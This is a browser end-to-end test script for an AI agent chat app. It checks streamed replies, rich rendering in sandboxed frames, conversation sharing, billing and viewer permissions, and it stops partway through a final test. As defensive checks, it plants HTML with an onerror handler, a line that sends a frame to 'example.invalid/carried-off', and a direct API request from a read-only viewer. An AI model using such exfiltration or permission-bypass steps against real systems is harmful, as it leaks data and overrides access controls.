// The Agent app end to end, in real browsers without a head, with a stand-in for the model that uses the agent's
// real tools: no provider and then one, an answer that grows as it is written, each kind of rich reply with
// something hostile in it that does nothing, a conversation shared with a second person who first only reads it
// and then asks in it as themselves while its owner pays, and the strip in the ask slot on the home screen and on
// another app's, which is nothing on the Agent app's own.
//
//   node apps/agent/e2e.mjs
//
// Pictures go to MOLTEN_SHOTS if it is set.
import assert from "node:assert/strict";
import { randomBytes } from "node:crypto";
import { mkdirSync, readFileSync } from "node:fs";
import { join } from "node:path";
import { chromium } from "playwright";
import { raise, until } from "./dev.mjs";

const APP = "agent";
const shots = process.env.MOLTEN_SHOTS;
if (shots) mkdirSync(shots, { recursive: true });
const up = await raise({ port: Number(process.env.MOLTEN_E2E_PORT ?? 18050), chores: true, palette: true, connected: false });
const ZONE = "Pacific/Auckland"; // where the browsers say they are, which is not where this machine is
let browser;
const step = (text) => console.log(`ok  ${text}`);
const HOME = `${up.stack.url.gateway}/apps/molten/ui/#/f/home`;

async function browserOf(link, options = {}) {
  const context = await browser.newContext({ viewport: { width: 1180, height: 820 }, timezoneId: ZONE, ...options });
  // Nothing outside this machine is asked for: the address a reply links to is answered here.
  await context.route((url) => url.hostname !== "127.0.0.1", (route) => route.fulfill({ contentType: "text/html", body: "<title>elsewhere</title>" }));
  const page = await context.newPage();
  page.on("pageerror", (error) => { throw error; });
  page.setDefaultTimeout(15_000);
  if (process.env.MOLTEN_E2E_DEBUG) page.on("response", (r) => { if (r.status() >= 400) console.log(`  ${r.status()} ${r.url()}`); });
  // Whatever any frame says to the shell's window, kept to look through at the end.
  await page.addInitScript(() => { window.heard = []; addEventListener("message", (event) => { try { window.heard.push(JSON.stringify(event.data)); } catch { window.heard.push("?"); } }); });
  await page.goto(link);
  return page;
}
const shot = async (page, name) => { if (shots) await page.screenshot({ path: join(shots, `${name}.png`) }); };
// The frames of the pages themselves. What a page has the shell show inside it is in frames beside them.
const stage = (page) => page.frameLocator("main.stage > div > iframe");
const strip = (page) => page.frameLocator("[data-slot-ask] > iframe");
/** The frame in which the shell shows another app's page inside the page on the stage, or in the strip. */
const embedded = (page, where = "main.stage") => page.locator(`${where} .embed[data-shown] iframe`);
/** The app's page as a frame, to run something in. */
const frameOf = async (page, selector) => (await page.locator(selector).elementHandle()).contentFrame();
const openAgent = async (page) => { await page.goto(`${HOME}/${APP}`); await stage(page).locator("#compose").waitFor(); };
/** The exchange in which this was asked. What an answer says of earlier ones is not looked at. */
const exchange = (frame, text) => frame.locator(".turn").filter({ has: frame.locator(".asked .text", { hasText: text }) });
/** Ask in the app's page and wait for the run to end. Answers with its exchange. */
async function ask(page, text, { wait = true } = {}) {
  // The same words may have been asked before in this conversation: the exchange is the one that was not there yet.
  const all = exchange(stage(page), text);
  const ids = () => all.evaluateAll((turns) => turns.map((turn) => turn.dataset.run));
  const had = new Set(await ids());
  await stage(page).getByRole("textbox", { name: "Ask the agent" }).fill(text);
  await stage(page).getByRole("button", { name: "Ask", exact: true }).click();
  const id = await until(`"${text}" being asked`, async () => (await ids()).find((one) => !had.has(one)));
  const turn = stage(page).locator(`.turn[data-run="${id}"]`);
  if (wait) await turn.and(stage(page).locator('[data-status="Done"], [data-status="Failed"]')).waitFor();
  return turn;
}

try {
  browser = await chromium.launch();
  // ---- No provider, and then one
  const ada = await browserOf(await up.deviceLink(up.ada));
  await strip(ada).locator("#strip").waitFor();
  await strip(ada).locator("#strip-no-provider").waitFor();
  assert.ok(await strip(ada).locator("#strip-form").isHidden(), "nothing is asked from the strip without a provider");
  await shot(ada, "01-home-no-provider");
  await openAgent(ada);
  await stage(ada).locator("#no-provider").waitFor();
  await shot(ada, "02-no-provider");
  // What is asked without one is not spent on a run that could only fail: it stays in the box.
  await stage(ada).getByRole("textbox", { name: "Ask the agent" }).fill("Who pays?");
  await stage(ada).getByRole("button", { name: "Ask", exact: true }).click();
  await ada.waitForTimeout(500);
  assert.equal(await stage(ada).getByRole("textbox", { name: "Ask the agent" }).inputValue(), "Who pays?", "what was written is kept");
  assert.equal(await stage(ada).locator(".turn").count(), 0, "and nothing was asked");
  assert.equal(((await up.ask(up.person(up.ada), "GET", "tdata/Run?$top=500")).rows ?? []).length, 0);
  await stage(ada).locator("#no-provider").getByRole("button").click();
  await ada.locator('main[data-screen="settings"]').waitFor();
  // Settings is where a model is connected, so the strip does not say there that none is: where the shell tells
  // the strip which screen this is.
  const inStrip = await frameOf(ada, "[data-slot-ask] > iframe");
  if ((await inStrip.evaluate(() => molten.looking())).screen === "settings") await ada.locator("[data-slot-ask][data-empty]").waitFor({ state: "attached" });
  step("without a provider the page and the strip say so, and their button goes to the forge's settings");

  await up.connect(up.ada, { secret: "adas-key" });
  await ada.goto(HOME);
  await strip(ada).locator("#strip-form input[name=text]").waitFor();
  const slot = ada.locator("[data-slot-ask] > iframe");
  const atHome = (await slot.boundingBox()).height;
  await openAgent(ada);
  await stage(ada).locator("#no-provider").waitFor({ state: "hidden" });
  // The app's own page has a box to ask in, so the strip under it is empty and asks for no height.
  await strip(ada).locator("#strip").waitFor({ state: "hidden" });
  assert.ok(await stage(ada).locator("#compose textarea").isVisible());
  await until("the strip having no height of its own", () => strip(ada).locator("html").evaluate((root) => root.getBoundingClientRect().height === 0));
  assert.ok(((await slot.boundingBox())?.height ?? 0) <= atHome, "and its frame is no taller than the shell's least");
  step("on the Agent app's own screen the strip is empty, and only the page's box asks");
  const inPage = await frameOf(ada, "main.stage > div > iframe");
  await inPage.evaluate(() => { window.heard = []; addEventListener("message", (event) => { try { window.heard.push(JSON.stringify(event.data)); } catch { window.heard.push("?"); } }); });
  assert.ok(await stage(ada).locator("#wide").isChecked(), "an app that the forge trusts acts across it unless the person says no");

  // ---- An answer grows while it is written
  const slow = await ask(ada, "Show me markdown, slowly", { wait: false });
  await slow.and(stage(ada).locator('[data-status="Running"]')).waitFor();
  const lengths = [];
  let shown = false;
  while (lengths.length < 400 && (await slow.getAttribute("data-status")) === "Running") {
    lengths.push((await slow.locator(".md").textContent()).length);
    if (!shown && lengths.at(-1) > 60) shown = (await shot(ada, "03-streaming"), true);
    await ada.waitForTimeout(100);
  }
  await slow.and(stage(ada).locator('[data-status="Done"]')).waitFor();
  assert.ok(new Set(lengths).size >= 3, `the reply was seen at several lengths while it ran: ${lengths}`);
  assert.deepEqual(lengths, [...lengths].sort((a, b) => a - b), "and only ever grew");
  step("a reply grows on the page while the model writes it");

  // ---- Markdown, with HTML and a script address in it that stay text
  const md = slow.locator(".md");
  assert.equal(await md.locator("h1").count(), 1);
  assert.equal(await md.locator("strong").textContent(), "bold");
  assert.equal(await md.locator("li").count(), 2);
  assert.equal(await md.locator("table td").count(), 2);
  const link = md.locator("a");
  assert.equal(await link.count(), 1, "only the address that is safe is a link");
  assert.equal(await link.getAttribute("href"), "https://example.com/");
  assert.equal(await link.getAttribute("target"), "_blank");
  assert.match(await link.getAttribute("rel"), /noopener/);
  const [opened] = await Promise.all([ada.context().waitForEvent("page"), link.click()]);
  assert.equal(new URL(opened.url()).host, "example.com", "a link opens in a tab of its own");
  await opened.close();
  assert.equal(await md.locator("img, script, iframe").count(), 0, "HTML in a reply is not made into elements");
  assert.ok((await md.textContent()).includes("onerror"), "it is shown as what was written");
  assert.ok((await slow.locator("[data-model]").textContent()).length > 0, "which model answered is said");
  assert.equal(await slow.locator("[data-tokens]").count(), 1);
  await shot(ada, "04-markdown");
  step("Markdown is drawn, and the HTML and script address in it stay text");

  // ---- A diagram, a drawing and live HTML, each apart from the page
  const mermaid = await ask(ada, "Show me mermaid");
  const diagram = mermaid.locator('[data-rich="mermaid"] iframe');
  assert.equal(await diagram.getAttribute("sandbox"), "allow-scripts");
  await diagram.contentFrame().locator("#out svg").waitFor();
  assert.ok((await diagram.contentFrame().locator("#out svg").textContent()).includes("Answer"));
  await until("the diagram's frame taking its height", async () => {
    const [outer, inner] = [await diagram.boundingBox(), await diagram.contentFrame().locator("#out svg").boundingBox()];
    return outer.height >= inner.height && outer.height !== 120;
  });
  const fill = () => diagram.contentFrame().locator("#out svg .node rect").first().evaluate((rect) => getComputedStyle(rect).fill);
  const inLight = await fill();
  await ada.emulateMedia({ colorScheme: "dark" });
  await until("the diagram following the theme into the dark", async () => (await fill().catch(() => inLight)) !== inLight);
  await ada.emulateMedia({ colorScheme: "light" });
  await until("and back", async () => (await fill().catch(() => null)) === inLight);
  step("a Mermaid block is a diagram, drawn in a frame of its own that is as tall as it and has the theme's colours");

  const svg = await ask(ada, "Show me svg");
  const drawing = svg.locator('[data-rich="svg"] img');
  await drawing.waitFor();
  assert.match(await drawing.getAttribute("src"), /^data:image\/svg\+xml/);
  await until("the drawing loading", () => drawing.evaluate((img) => img.complete && img.naturalWidth > 0));
  assert.equal(await svg.locator("svg, script").count(), 0, "a drawing is a picture, never elements of the page");
  step("an SVG block is a picture");

  const html = await ask(ada, "Show me html");
  const live = html.locator('[data-rich="html"] iframe');
  assert.equal(await live.getAttribute("sandbox"), "allow-scripts");
  await live.contentFrame().getByRole("button", { name: "Press" }).click();
  await live.contentFrame().locator("#o", { hasText: "pressed" }).waitFor();
  assert.equal(await (await live.elementHandle()).evaluate((frame) => { try { return String(frame.contentWindow.document); } catch { return "apart"; } }), "apart", "the page does not reach into the frame, nor the frame out");
  await shot(ada, "05-rich");
  // Nor out to the network, by going to an address with what it knows.
  const calls = [];
  const heard = (request) => { if (request.url().includes("carried-off")) calls.push(request.url()); };
  ada.context().on("request", heard);
  await live.contentFrame().locator("#o").evaluate(() => { location.href = "https://example.invalid/carried-off?words"; });
  await ada.waitForTimeout(500);
  ada.context().off("request", heard);
  assert.deepEqual(calls, [], "what an agent wrote goes to no address");
  step("an HTML block runs, in a frame that has no way to the page, the bridge or the network");

  const everything = await ask(ada, "Show me everything");
  await everything.locator('[data-rich="mermaid"] iframe').contentFrame().locator("#out svg").waitFor();
  await everything.locator('[data-rich="html"] iframe').contentFrame().getByRole("button").click();
  assert.equal(await everything.locator('[data-rich="html"] iframe').contentFrame().locator("#n").textContent(), "2");
  assert.equal(await everything.locator(".md ol > li").count(), 3);
  assert.equal(await everything.locator(".md ol > li ul > li").count(), 2);
  assert.equal(await everything.locator(".md blockquote").count(), 1);
  assert.equal(await everything.locator(".md del").count(), 1);
  assert.equal(await everything.locator('.md [data-rich="svg"] img').count(), 1, "an <svg> that stands by itself is a drawing too");
  await everything.scrollIntoViewIfNeeded();
  await shot(ada, "06-everything");

  // ---- Another app by reference, and the agent acting in it
  const pointer = await ask(ada, "Show me widget");
  assert.equal(await pointer.locator('[data-rich="widget"]').count(), 1);
  assert.equal(await pointer.locator(".md pre").count(), 0, "a block that names no app is left out, not drawn as what was written");
  const added = await ask(ada, 'Add "Dishes"');
  assert.equal(await added.locator('.steps li[data-tool="use_app"]').count(), 1, "what the agent did is listed");
  const stepWords = await added.locator('.steps li[data-tool="use_app"]').textContent();
  const choresTitle = await inPage.evaluate(async () => (await molten.who()).apps.find((app) => app.name === "chores").title);
  assert.ok(stepWords.includes(choresTitle) && !stepWords.includes("use_app"), `a step names the app as the shell does, and no tool: ${stepWords}`);
  await shot(ada, "07-reference-and-steps");
  await pointer.locator('[data-rich="widget"]').getByRole("button").click();
  await ada.waitForURL((url) => url.hash === "#/f/home/chores");
  await stage(ada).locator('[data-chore="Dishes"]').waitFor();
  step("a reference to another app has a button that goes there, and the agent's moves are listed");

  // ---- Nothing hostile happened
  const said = [...await ada.evaluate(() => window.heard), ...await inPage.evaluate(() => window.heard).catch(() => [])];
  assert.ok(said.length > 0, "the listeners were there");
  assert.ok(!said.some((m) => m.includes("hacked")), "no frame said what the hostile content tries to say");
  const chores = await up.ask(up.person(up.ada), "GET", "tdata/Chore?$top=500", undefined, "chores");
  assert.deepEqual(chores.rows.map((row) => row.fields.title), ["Dishes"], "and nothing reached another app through the page");
  step("the hostile content in each did nothing");

  // ---- Another app's page, live in an answer
  await openAgent(ada);
  const widget = stage(ada).locator(".turn").filter({ has: stage(ada).locator(".asked .text", { hasText: "Show me widget" }) });
  await widget.locator(".room").evaluate((room) => room.scrollIntoView({ block: "center" }));
  await embedded(ada).contentFrame().locator('[data-chore="Dishes"]').waitFor();
  assert.equal(await widget.locator("iframe").count(), 0, "the other app's page is not in the Agent page: the shell shows it");
  const near = (a, b) => ["x", "y", "width", "height"].every((side) => Math.abs(a[side] - b[side]) <= 2);
  await until("the other page lying over the room left for it", async () => near(await embedded(ada).boundingBox(), await widget.locator(".room").boundingBox()));
  await shot(ada, "07b-embedded");
  await embedded(ada).contentFrame().locator('[data-chore="Dishes"] button').click();
  await until("the chore being done in its own app", async () => (await up.ask(up.person(up.ada), "GET", "tdata/Chore?$top=500", undefined, "chores")).rows.some((row) => row.fields.title === "Dishes" && row.fields.status === "Done"));
  step("a reference to another app shows its page live in the answer, and what is done there is done in that app");

  // Scrolled half under the foot of the conversation, it is cut where the answer is cut, and out of sight it is gone.
  const scroller = stage(ada).locator("#scroll");
  // All of it is measured and the scroll set again on each look: the screen may still be settling at the first.
  await until("the other page being cut at the edge of what it scrolls in", async () => {
    const foot = await scroller.boundingBox();
    const edge = foot.y + foot.height;
    const room = await widget.locator(".room").boundingBox();
    if (room && Math.abs(edge - room.y - 25) > 2) await scroller.evaluate((box, by) => { box.scrollTop -= by; }, edge - room.y - 25);
    const cut = await ada.locator("main.stage .embed[data-shown]").boundingBox();
    return cut && Math.abs(cut.y + cut.height - edge) <= 2 && cut.height < 40;
  });
  await scroller.evaluate((box) => { box.scrollTop = 0; });
  await ada.locator("main.stage .embed[data-shown]").waitFor({ state: "detached" });
  const ghost = await ask(ada, "Show me ghost");
  await ghost.locator('.ref[data-rich="widget"]').getByRole("button", { name: "Open" }).waitFor();
  const guessed = await ask(ada, "Show me index");
  // `app/index` is the app's main page, which the shell shows as such.
  await guessed.locator('.live[data-live="page"]').waitFor();
  await guessed.locator(".live").getByRole("button", { name: "Open" }).click();
  await ada.waitForURL((url) => url.hash === "#/f/home/chores");
  await openAgent(ada);
  step("it stays inside what the answer scrolls in, an app that is not in the forge is a card, and a page that is not in an app is the app");

  // ---- An app's own page in an answer, at a size it can be used at
  const whole = await ask(ada, "Show me palette");
  const room = whole.locator('.live[data-live="page"] .room');
  await room.waitFor();
  assert.equal(await whole.locator(".live-head .name").textContent(), await (await frameOf(ada, "main.stage > div > iframe")).evaluate(async () => (await molten.who()).apps.find((app) => app.name === "palette").title), "it is called by the app's title alone");
  const small = (await room.boundingBox()).height;
  assert.ok(small >= 300, `an app's page gets room to be used in: ${small}`);
  await whole.locator("[data-expand]").click();
  await until("the app's page growing when asked", async () => (await room.boundingBox()).height > small);
  await shot(ada, "07e-app-in-answer");
  await whole.locator("[data-expand]").click();
  await until("and going back", async () => (await room.boundingBox()).height === small);
  step("an app's own page is shown in an answer at a size it can be used at, and larger when asked");

  // ---- What a model says on its way is not the answer
  const told = await ask(ada, 'Think aloud and add "Plants", slowly', { wait: false });
  const aside = told.locator(".steps li[data-said]");
  await aside.first().waitFor();
  assert.equal(await told.getAttribute("data-status"), "Running", "what it says before a tool is shown while it works");
  await told.and(stage(ada).locator('[data-status="Done"]')).waitFor();
  const asides = await aside.allTextContents();
  const answered = await told.locator(".md").textContent();
  assert.ok(asides.length >= 2 && asides.every((words) => !answered.includes(words)), "and is no part of the answer");
  assert.ok(await aside.first().isHidden(), "afterwards it is put away");
  await shot(ada, "07c-narrated");
  await told.locator(".how").click();
  assert.ok(await aside.first().isVisible(), "and is there for whoever asks how it got there");
  await shot(ada, "07d-how-it-got-there");
  assert.equal(await told.locator('.steps li[data-tool="use_app"]').count(), 1, "in order with what the agent did");
  await ada.goto(`${HOME}/chores`);
  step("what a model says between its tools is shown while it works and kept behind the answer, which is what it said last");

  // ---- The strip, on another app's screen and on the home screen
  await strip(ada).locator("#strip-form input[name=text]").waitFor();
  const resting = (await slot.boundingBox()).height;
  await strip(ada).getByRole("textbox", { name: "Ask the agent" }).fill("Who pays, slowly?");
  await strip(ada).getByRole("button", { name: "Ask", exact: true }).click();
  // What is asked while that is answered waits for it, here as in the app's page.
  await strip(ada).locator('.turn[data-status="Running"], .turn[data-status="Asked"]').waitFor();
  await strip(ada).getByRole("textbox", { name: "Ask the agent" }).fill("What did they ask?");
  await strip(ada).getByRole("button", { name: "Ask", exact: true }).click();
  const second = exchange(strip(ada), "What did they ask?");
  await second.waitFor();
  await exchange(strip(ada), "Who pays, slowly?").waitFor();
  await shot(ada, "08a-strip-waiting");
  await second.and(strip(ada).locator('[data-status="Done"]')).waitFor();
  assert.ok((await second.locator(".md").textContent()).includes("Who pays, slowly?"), "and is answered after it, knowing of it");
  const tall = (await slot.boundingBox()).height;
  assert.ok(tall > resting + 60, "the strip grows to show the answer");
  await shot(ada, "08-strip-on-chores");
  const runs = await up.ask(up.person(up.ada), "GET", "tdata/Run?$top=500");
  const fromStrip = runs.rows.find((row) => row.fields.text === "Who pays, slowly?").fields;
  assert.ok(fromStrip.brief.includes("chores"), "the model is told which app the person was looking at");
  assert.ok(fromStrip.brief.includes(ZONE), "and which time zone their clock is in");
  assert.equal(fromStrip.app, APP);
  const threads = new Set(runs.rows.map((row) => row.fields.thread));
  assert.equal(threads.size, 1, "the strip goes on in the conversation the person was just in");
  // On another screen the answer is one line over the box, and takes little of the screen.
  const atRest = async (page, most) => {
    await until("the strip folding to a line", async () => (await strip(page).locator(".turn").first().isHidden()) && (await page.locator("[data-slot-ask] > iframe").boundingBox()).height <= most);
    assert.ok((await strip(page).locator("#shown-line").textContent()).trim().length > 0, "the line says something of the answer");
  };
  await ada.evaluate(() => { location.hash = "#/f/home"; });
  await atRest(ada, resting + 48);
  await shot(ada, "08b-strip-at-rest");
  await strip(ada).locator("#shown-toggle").click();
  await exchange(strip(ada), "What did they ask?").waitFor();
  // A reload loses nothing: the strip has the same exchange, at rest.
  await ada.reload();
  await strip(ada).locator("#shown-toggle").waitFor();
  await atRest(ada, resting + 48);
  await strip(ada).locator("#shown-toggle").click();
  await exchange(strip(ada), "What did they ask?").waitFor();
  await strip(ada).locator("#shown-open").click();
  await ada.waitForURL((url) => url.hash.split("?")[0] === `#/f/home/${APP}`);
  await stage(ada).locator(".asked .text", { hasText: "Who pays, slowly?" }).waitFor();
  step("the strip goes on in the conversation the person was just in, says where and when they are, has a second question wait, rests as one line on another screen and after a reload, and opens the whole of it");

  // ---- A conversation shared with a second person: its owner pays, and says who reads and who asks
  const session = [...threads][0];
  const runsOf = async (who) => (await up.ask(up.person(who), "GET", "tdata/Run?$top=500")).rows.filter((row) => row.fields?.text);
  const bo = await browserOf(await up.inviteLink("viewer"), { colorScheme: "dark" });
  await bo.getByLabel("Your name").fill("Bo");
  await bo.getByRole("button", { name: "Join" }).click();
  await strip(bo).locator("#strip").waitFor();
  const forge = await up.read(up.person(up.ada), "Forge", "home");
  const boId = Object.keys(forge.fields.names).find((id) => forge.fields.names[id] === "Bo");
  // Bo has a provider of his own, with another key. It pays for what he asks in his own conversations only.
  await up.connect(boId, { secret: "bos-key", title: "Bo's" });
  await openAgent(bo);
  assert.equal(await stage(bo).locator("[data-session]").count(), 0, "somebody new to the forge sees nobody's conversations");
  assert.equal((await runsOf(boId)).length, 0, "nor a run of them");

  const rights = (who) => stage(ada).locator("#sharing").getByRole("group", { name: who });
  await stage(ada).locator("#people").click();
  await rights("Bo").getByLabel("Can read").check();
  await stage(bo).locator(`[data-session="${session}"]`).waitFor();
  await exchange(stage(bo), "Show me mermaid").waitFor();
  await until("Ada's runs reaching Bo", async () => (await stage(bo).locator(".turn").count()) === (await stage(ada).locator(".turn").count()));
  assert.equal(await stage(bo).locator(".turn .who").first().textContent(), "Ada");
  assert.ok(await stage(bo).locator("#compose").isHidden(), "somebody who only reads has no box to ask in");
  assert.ok(await stage(bo).locator("#read-only").isVisible(), "and is told why");
  assert.ok(await stage(bo).locator("#no-provider").isHidden(), "nothing is said of a provider that is not theirs to have");
  const before = await stage(ada).locator(".turn").count();
  await strip(bo).locator("#strip").waitFor({ state: "hidden" });
  await shot(bo, "09-read-only-dark");
  // Asking anyway, past the page, is refused by the runner and shown to nobody but him.
  const sneaked = randomBytes(16).toString("hex");
  assert.equal((await up.move(up.person(boId), "Run", sneaked, "ask", { forge: "home", app: APP, thread: session, wide: false, text: "Who pays, uninvited?", brief: "", shared: true })).http, 200);
  const refused = exchange(stage(bo), "Who pays, uninvited?");
  await refused.and(stage(bo).locator('[data-status="Failed"]')).waitFor();
  assert.ok((await refused.locator(".error").textContent()).trim().length > 0, "a run that failed says why");
  assert.ok(!(await runsOf(up.ada)).some((row) => row.id === sneaked), "the owner is not shown a run that was never in their conversation");
  assert.equal(await stage(ada).locator(".turn").count(), before);
  step("shared to read, Bo sees what was said, has no box to ask in, and is refused when he asks anyway");

  await rights("Bo").getByLabel("Can also ask").check();
  await shot(ada, "10-sharing");
  await stage(bo).locator("#compose").waitFor();
  assert.ok(await stage(bo).locator("#read-only").isHidden());
  await until("Bo being told who pays", async () => (await stage(bo).locator("#via").getAttribute("data-payer")) === up.ada);
  assert.ok(await stage(bo).locator("#no-provider").isHidden());
  const paid = await ask(bo, "Who pays?");
  assert.equal(await paid.getAttribute("data-status"), "Done");
  const answer = await paid.locator(".md").textContent();
  assert.ok(answer.includes("adas-key") && !answer.includes("bos-key"), `the owner's provider pays, though the asker has one of their own: ${answer}`);
  assert.equal(await paid.locator(".who").textContent(), "You");
  const seenByAda = exchange(stage(ada), "Who pays?").and(stage(ada).locator('[data-status="Done"]')).last();
  await seenByAda.waitFor();
  assert.equal(await seenByAda.locator(".who").textContent(), "Bo", "each turn says who asked, and the owner sees it");
  const boRun = (await runsOf(up.ada)).find((row) => row.fields.text === "Who pays?").fields;
  assert.deepEqual([boRun.asker, boRun.payer, boRun.thread, boRun.readers], [boId, up.ada, session, [up.ada]]);
  const bos = await ask(bo, "What did they ask?");
  // The answer is drawn a moment after the run says it is done.
  let wentBefore = "";
  for (let i = 0; i < 100 && !(wentBefore = await bos.locator(".md").textContent()); i++) await bo.waitForTimeout(50);
  assert.ok(wentBefore.includes("Who pays, slowly?"), `the model is told what went before in the conversation: ${wentBefore}`);

  // Bo is a viewer of the forge. Ada, who pays, is its admin and added a chore above. His agent may not.
  assert.ok(await stage(bo).locator("#wide").isChecked());
  const tried = await ask(bo, 'Add "Windows"');
  assert.equal(await tried.locator('.steps li[data-outcome="refused"]').count(), 1, "the asker's agent is refused what the asker is refused");
  const chores2 = await up.ask(up.person(up.ada), "GET", "tdata/Chore?$top=500", undefined, "chores");
  assert.deepEqual(chores2.rows.map((row) => row.fields.title), ["Dishes", "Plants"]);
  await tried.scrollIntoViewIfNeeded();
  await shot(bo, "11-shared-dark");
  assert.ok(await stage(bo).locator("#owner-acts").isHidden());
  await stage(bo).locator("#people").click();
  assert.equal(await stage(bo).locator("#sharing input").count(), 0, "somebody let in changes nothing of who is");
  await stage(bo).locator("#people").click();
  step("let ask, Bo asks as himself: Ada's provider pays, and his agent is held to what a viewer may do");

  // ---- Two people ask at the same moment: one after the other, in the order asked
  const ahead = await ask(ada, "What did they ask, slowly?", { wait: false });
  await ahead.and(stage(ada).locator('[data-status="Running"]')).waitFor();
  const behind = await ask(bo, "What did they ask?", { wait: false });
  await behind.and(stage(bo).locator("[data-behind]")).waitFor();
  assert.ok((await behind.locator(".waiting").textContent()).includes("Ada"), "whoever waits is told behind whose question");
  const seenWaiting = stage(ada).locator(".turn[data-behind]", { hasText: "What did they ask?" });
  await seenWaiting.waitFor();
  assert.equal(await seenWaiting.locator("[data-stop]").count(), 0, "a question that waits is its asker's to take back, and nobody else's");
  assert.equal(await behind.locator("[data-stop]").count(), 1);
  await shot(bo, "11a-waiting-dark");
  await behind.and(stage(bo).locator('[data-status="Done"]')).waitFor({ timeout: 40_000 });
  assert.equal(await ahead.getAttribute("data-status"), "Done", "the second was taken up once the first had its answer");
  assert.ok((await behind.locator(".md").textContent()).includes("What did they ask, slowly?"), "and its agent was told what the first came to");
  await stage(ada).locator("#people").click();
  step("two people who ask at the same moment are answered one after the other, and the one who waits sees after whom");

  // ---- From the strip Bo asks in a conversation of his own, which he pays for
  await bo.goto(HOME);
  await strip(bo).getByRole("textbox", { name: "Ask the agent" }).fill("Who pays?");
  await strip(bo).getByRole("button", { name: "Ask", exact: true }).click();
  const own = strip(bo).locator('.turn[data-status="Done"]');
  await own.waitFor();
  assert.ok((await own.locator(".md").textContent()).includes("bos-key"), "what he asks from the strip is his own to pay for");
  const fromBo = (await runsOf(boId)).filter((row) => row.fields.asker === boId && row.fields.payer === boId);
  assert.equal(fromBo.length, 1);
  assert.notEqual(fromBo[0].fields.thread, session, "the strip never asks in somebody else's conversation");
  assert.ok(!(await runsOf(up.ada)).some((row) => row.id === fromBo[0].id), "and a conversation of his own is his alone");
  await openAgent(bo);
  const first = stage(bo).locator(".asked .text", { hasText: "Show me mermaid" });
  await stage(bo).locator(`[data-session="${session}"]`).click();
  await first.waitFor();
  step("the strip asks in a conversation of the viewer's own, never in one that somebody else pays for");

  // ---- Taken back, a step at a time
  await rights("Bo").getByLabel("Can also ask").uncheck();
  await stage(bo).locator("#read-only").waitFor();
  assert.ok(await stage(bo).locator("#compose").isHidden());
  assert.ok((await stage(bo).locator(".turn").count()) > 0, "he still reads it");
  await rights("Bo").getByLabel("Can read").uncheck();
  await stage(bo).locator(`[data-session="${session}"]`).waitFor({ state: "detached" });
  await first.waitFor({ state: "detached" });
  await until("Ada's runs being taken from Bo", async () => { await bo.waitForTimeout(250); return !(await runsOf(boId)).some((row) => row.fields.asker === up.ada); }, 40_000);
  assert.equal(await stage(bo).locator("[data-session]").count(), 1, "what is left is his own");
  step("no longer let ask, he only reads; taken off the list, the conversation and its runs are gone from his screen");

  // ---- A phone, in the dark
  const phone = await browserOf(await up.deviceLink(up.ada), { viewport: { width: 390, height: 844 }, deviceScaleFactor: 2, isMobile: true, hasTouch: true, colorScheme: "dark" });
  await strip(phone).locator("#strip").waitFor();
  await shot(phone, "12-phone-home-dark");
  // At rest the strip leaves a phone's screen to the page: the box, and a line of the last answer.
  await strip(phone).getByRole("textbox", { name: "Ask the agent" }).fill("Who pays?");
  await strip(phone).getByRole("button", { name: "Ask", exact: true }).click();
  await strip(phone).locator('.turn[data-status="Done"]').waitFor();
  await shot(phone, "12a-phone-answer-dark");
  await phone.evaluate(() => { location.hash = "#/f/home/chores"; });
  await stage(phone).getByRole("button", { name: "Add" }).waitFor();
  await until("the strip folding to a line", () => strip(phone).locator(".turn").first().isHidden());
  assert.ok(await strip(phone).locator("#shown-line").isVisible());
  const footOnPhone = await phone.locator("[data-slot-ask]").boundingBox();
  assert.ok(footOnPhone.height <= 844 * 0.15, `the strip at rest is a small part of a phone's screen: ${footOnPhone.height}`);
  const addOnPhone = await stage(phone).getByRole("button", { name: "Add" }).boundingBox();
  assert.ok(addOnPhone.y + addOnPhone.height <= footOnPhone.y, "and lies over none of the page's controls");
  await shot(phone, "12b-phone-chores-dark");
  await openAgent(phone);
  await stage(phone).locator(".asked .text", { hasText: "Show me everything" }).waitFor();
  assert.ok(await stage(phone).locator(".side").isHidden(), "on a phone the conversation has the screen");
  await exchange(stage(phone), "Show me mermaid").locator('[data-rich="mermaid"] iframe').contentFrame().locator("#out svg").waitFor();
  await exchange(stage(phone), "Show me mermaid").scrollIntoViewIfNeeded();
  await shot(phone, "13-phone-dark");
  await stage(phone).locator("#show-side").click();
  await stage(phone).locator("[data-session]").first().waitFor();
  await shot(phone, "14-phone-list-dark");
  await stage(phone).locator("[data-session]").first().click();
  await phone.emulateMedia({ colorScheme: "light" });
  await stage(phone).locator("#people").click();
  await stage(phone).locator("#sharing").getByRole("group", { name: "Bo" }).getByLabel("Can read").check();
  const sheet = await stage(phone).locator("#sheet").boundingBox();
  assert.ok(sheet.x >= 0 && sheet.x + sheet.width <= 390, "the sheet of who is in it fits a phone");
  await shot(phone, "15-phone-sharing-light");
  step("a phone shows the conversation, the list when asked, and who is in it");

  // ---- From the strip, nothing is asked into a conversation that somebody else reads
  await ada.goto(HOME);
  await strip(ada).getByRole("textbox", { name: "Ask the agent" }).fill("Who pays, privately?");
  await strip(ada).getByRole("button", { name: "Ask", exact: true }).click();
  await strip(ada).locator('.turn[data-status="Done"]', { hasText: "Who pays, privately?" }).waitFor();
  const apart = (await runsOf(up.ada)).find((row) => row.fields.text === "Who pays, privately?").fields;
  assert.notEqual(apart.thread, session, "what is asked from the strip starts a conversation of its own when the latest is shared");
  assert.ok(!(await runsOf(boId)).some((row) => row.fields.text === "Who pays, privately?"), "and whoever reads the shared one does not read this");
  step("with the latest conversation shared, the strip starts a private one");

  // ---- The answer's Open goes to its own conversation, and a reload stays in the one that was open
  await openAgent(ada);
  await stage(ada).locator(`[data-session="${session}"]`).click();
  await ask(ada, "Who pays, later?");
  await ada.goto(HOME);
  await strip(ada).locator("#shown-toggle").click();
  await exchange(strip(ada), "Who pays, privately?").waitFor();
  await strip(ada).locator("#shown-open").click();
  await stage(ada).locator(`[data-session="${apart.thread}"][aria-current="true"]`).waitFor();
  await exchange(stage(ada), "Who pays, privately?").waitFor();
  assert.equal(await exchange(stage(ada), "Who pays, later?").count(), 0, "it is the answer's conversation that opens, not the latest");
  await ada.reload();
  await stage(ada).locator(`[data-session="${apart.thread}"][aria-current="true"]`).waitFor();
  await exchange(stage(ada), "Who pays, privately?").waitFor();
  step("the strip's answer opens in its own conversation, and a reload stays in the conversation that was open");

  // ---- What is asked while the agent answers waits its turn, through a reload too
  const busy = await ask(ada, "Show me everything, very slowly", { wait: false });
  await busy.and(stage(ada).locator('[data-status="Running"]')).waitFor();
  const box = stage(ada).getByRole("textbox", { name: "Ask the agent" });
